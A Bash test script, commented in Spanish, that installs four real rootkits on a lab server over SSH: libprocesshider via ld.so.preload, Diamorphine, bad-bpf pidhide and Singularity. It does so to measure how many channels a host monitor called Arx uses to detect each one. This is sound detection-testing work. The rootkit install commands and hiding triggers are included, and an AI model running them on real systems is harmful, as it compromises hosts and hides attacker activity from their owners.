#!/usr/bin/env bash
# rc9 · rootkits de verdad contra la vista cruzada de Arx (punto 2 de Mauricio). Solo en servidores de laboratorio:
# carga código hostil en el kernel; un módulo escondido no se descarga, así que al final se reinicia el servidor.
#
#   ARX_HOST="-F cfg servidor" bash lab/rootkit-lab.sh preload       # libprocesshider (LD_PRELOAD)
#   ARX_HOST="-F cfg servidor" bash lab/rootkit-lab.sh diamorphine   # módulo del kernel que se borra de la lista
#   ARX_HOST="-F cfg servidor" bash lab/rootkit-lab.sh badbpf        # eBPF: pidhide (bpf_probe_write_user)
#   ARX_HOST="-F cfg servidor" bash lab/rootkit-lab.sh singularity   # rc10: módulo ftrace para kernels 6.x que se
#                                                                    # esconde de todo (taint, kcore, cgroup.procs…)
#
# Singularity: su disparador ICMP solo acepta 127.0.0.1 (por defecto) y su escritura falsea lo que contiene su nombre
# o «taint» en tuberías: por eso aquí los ficheros escondidos usan su otro patrón («jira»). Su puerto es el 8081.
#
# Por muestra: lo instala y lo activa (con un proceso «rlab-hidden» que esconder), espera a que Arx lo vea en su
# barrido (como mucho WAIT segundos, y fuerza la pasada media con arx triage), y cuenta por cuántos canales lo vio:
# meta del plan, al menos 2 canales independientes por muestra y lo ligero en ≤ 30 s.
set -uo pipefail
cd "$(dirname "$0")/.."
: "${ARX_HOST:?ARX_HOST=\"opciones ssh destino\" (como root)}"
SAMPLE=${1:?preload | diamorphine | badbpf | singularity}
WAIT=${WAIT:-120}
h() { ssh $ARX_HOST "bash -c $(printf %q "$1")"; }
echo "▸ $(h 'hostname') · $(h 'uname -r') · $(h 'arx --version') · $SAMPLE"
SINCE=$(h "date +%s")
count() { h "grep -c '\"finding_kind\": \"rootkit_' /var/lib/arx/incidents.jsonl 2>/dev/null; true" | tail -1; }
BASE=$(count)
h "pkill -x rlab-hidden 2>/dev/null; cp /bin/sleep /usr/local/bin/rlab-hidden
   (setsid /usr/local/bin/rlab-hidden 86400 </dev/null >/dev/null 2>&1 &); sleep 0.5; pgrep -x rlab-hidden" > /dev/null
PID=$(h "pgrep -x rlab-hidden | head -1")
echo "  proceso a esconder: rlab-hidden (pid $PID)"
deps() {   # uno a uno: un paquete que no existe en esta distribución no deja sin los demás
    h "if command -v apt-get >/dev/null; then for p in $1; do DEBIAN_FRONTEND=noninteractive apt-get install -y -qq \$p >/dev/null 2>&1; done
       else for p in $2; do dnf -y -q install \$p >/dev/null 2>&1; done; fi; true"; }
case $SAMPLE in
  preload)
    deps "git build-essential" "git gcc make"
    h "set -e; rm -rf /root/rk && git clone -q https://github.com/gianlucaborello/libprocesshider /root/rk
       cd /root/rk && sed -i 's/evil_script.py/rlab-hidden/' processhider.c && make -s
       cp libprocesshider.so /usr/local/lib/ && echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload"
    h "ps -e | grep -c rlab-hidden || true" | sed 's/^/  ps lo ve (0 = escondido): /'
    h "systemctl restart arx"   # el guardián también carga la librería: ve lo que ven los demás programas
    ;;
  diamorphine)
    deps "git build-essential linux-headers-\$(uname -r)" "git gcc make kernel-devel-\$(uname -r) elfutils-libelf-devel"
    h "set -e; rm -rf /root/rk && git clone -q https://github.com/m0nad/Diamorphine /root/rk && cd /root/rk && make -s
       insmod diamorphine.ko; kill -31 $PID 2>/dev/null || true"
    h "grep -c diamorphine /proc/modules || true" | sed 's/^/  en \/proc\/modules (0 = escondido): /'
    h "ps -e | grep -c rlab-hidden || true" | sed 's/^/  ps lo ve (0 = escondido): /'
    ;;
  badbpf)
    deps "git clang llvm libbpf-dev libelf-dev zlib1g-dev make gcc pkg-config linux-tools-common linux-tools-\$(uname -r) bpftool" \
         "git clang llvm libbpf-devel elfutils-libelf-devel zlib-devel make gcc bpftool"
    h "set -e; rm -rf /root/rk && git clone -q --recurse-submodules https://github.com/pathtofile/bad-bpf /root/rk
       cd /root/rk/src && make -s pidhide >/dev/null 2>&1 || make pidhide
       (setsid ./pidhide --pid-to-hide $PID </dev/null >/root/rk/pidhide.log 2>&1 &); sleep 3"
    h "ps -e | grep -c rlab-hidden || true" | sed 's/^/  ps lo ve (0 = escondido): /'
    ;;
  singularity)
    deps "git build-essential linux-headers-\$(uname -r)" "git gcc make kernel-devel-\$(uname -r) elfutils-libelf-devel"
    h "set -e; rm -rf /root/rk && git clone -q --depth 1 https://github.com/MatheuZSecurity/Singularity /root/rk
       cd /root/rk && grep -q '\"127.0.0.1\"' include/core.h && make -s >/dev/null 2>&1
       echo lab > /etc/jira_lab.conf; mkdir -p /root/jira_lab
       (setsid python3 -c 'import socket,time; s=socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind((\"0.0.0.0\", 8081)); s.listen(); time.sleep(86400)' </dev/null >/dev/null 2>&1 &)
       sleep 0.5; insmod /root/rk/*.ko; sleep 1; kill -59 $PID 2>/dev/null || true"
    h "ls /etc | grep -c jira_lab || true" | sed 's/^/  ls lo ve (0 = escondido): /'
    h "ps -e | grep -c rlab-hidden || true" | sed 's/^/  ps lo ve (0 = escondido): /'
    h "ss -ltn | grep -c :8081 || true" | sed 's/^/  ss ve el 8081 (0 = escondido): /'
    ;;
  *) echo "muestra desconocida: $SAMPLE"; exit 2 ;;
esac
T0=$(date +%s)
echo "  esperando al barrido de Arx (como mucho ${WAIT} s)…"
FIRST=""
for _ in $(seq 1 $((WAIT / 5))); do
    [ "$(count)" -gt "${BASE:-0}" ] 2>/dev/null && { FIRST=$(( $(date +%s) - T0 )); break; }
    sleep 5
done
echo "  primer aviso del guardián: ${FIRST:-ninguno en ${WAIT} s} s"
echo "  arx triage (la vista cruzada entera, ahora):"
h "arx triage --json 2>/dev/null" | python3 -c "
import json, sys
try:
    d = json.load(sys.stdin)
except ValueError:
    d = {}
for f in (d.get('findings') or []) if isinstance(d, dict) else d:
    if str(f.get('kind', '')).startswith(('rootkit_', 'kernel_module', 'preload', 'injected')) or f.get('check') == 'rootkits':
        print('   ', f.get('sev'), f.get('kind'), '·', (f.get('detail') or '')[:150])
"
echo "  avisos del guardián desde el comienzo:"
h "python3 - <<'PY'
import json
from datetime import datetime
kinds = set()
for line in open('/var/lib/arx/incidents.jsonl'):
    try:
        e = json.loads(line)
    except ValueError:
        continue
    k = str(e.get('finding_kind') or '')
    if e.get('kind') == 'incident' and e.get('sev') in ('crit', 'high') \
            and datetime.fromisoformat(e['at']).timestamp() >= $SINCE:
        kinds.add(k)
        print('   ', e.get('sev'), k, '·', (e.get('detail') or '')[:150])
print('  canales distintos:', len(kinds), sorted(kinds))
PY"
echo "  limpieza: ${SAMPLE} → $( [ "$SAMPLE" = preload ] && echo 'quitar la librería' || echo 'reiniciar el servidor')"
case $SAMPLE in
  preload) h "sed -i '\\#/usr/local/lib/libprocesshider.so#d' /etc/ld.so.preload; [ -s /etc/ld.so.preload ] || rm -f /etc/ld.so.preload
              rm -f /usr/local/lib/libprocesshider.so; pkill -x rlab-hidden; systemctl restart arx" ;;
  *) h "pkill -f '[p]idhide'; pkill -x rlab-hidden; rm -rf /etc/jira_lab.conf /root/jira_lab
        (sleep 1; systemctl reboot) </dev/null >/dev/null 2>&1 &" ;;
esac
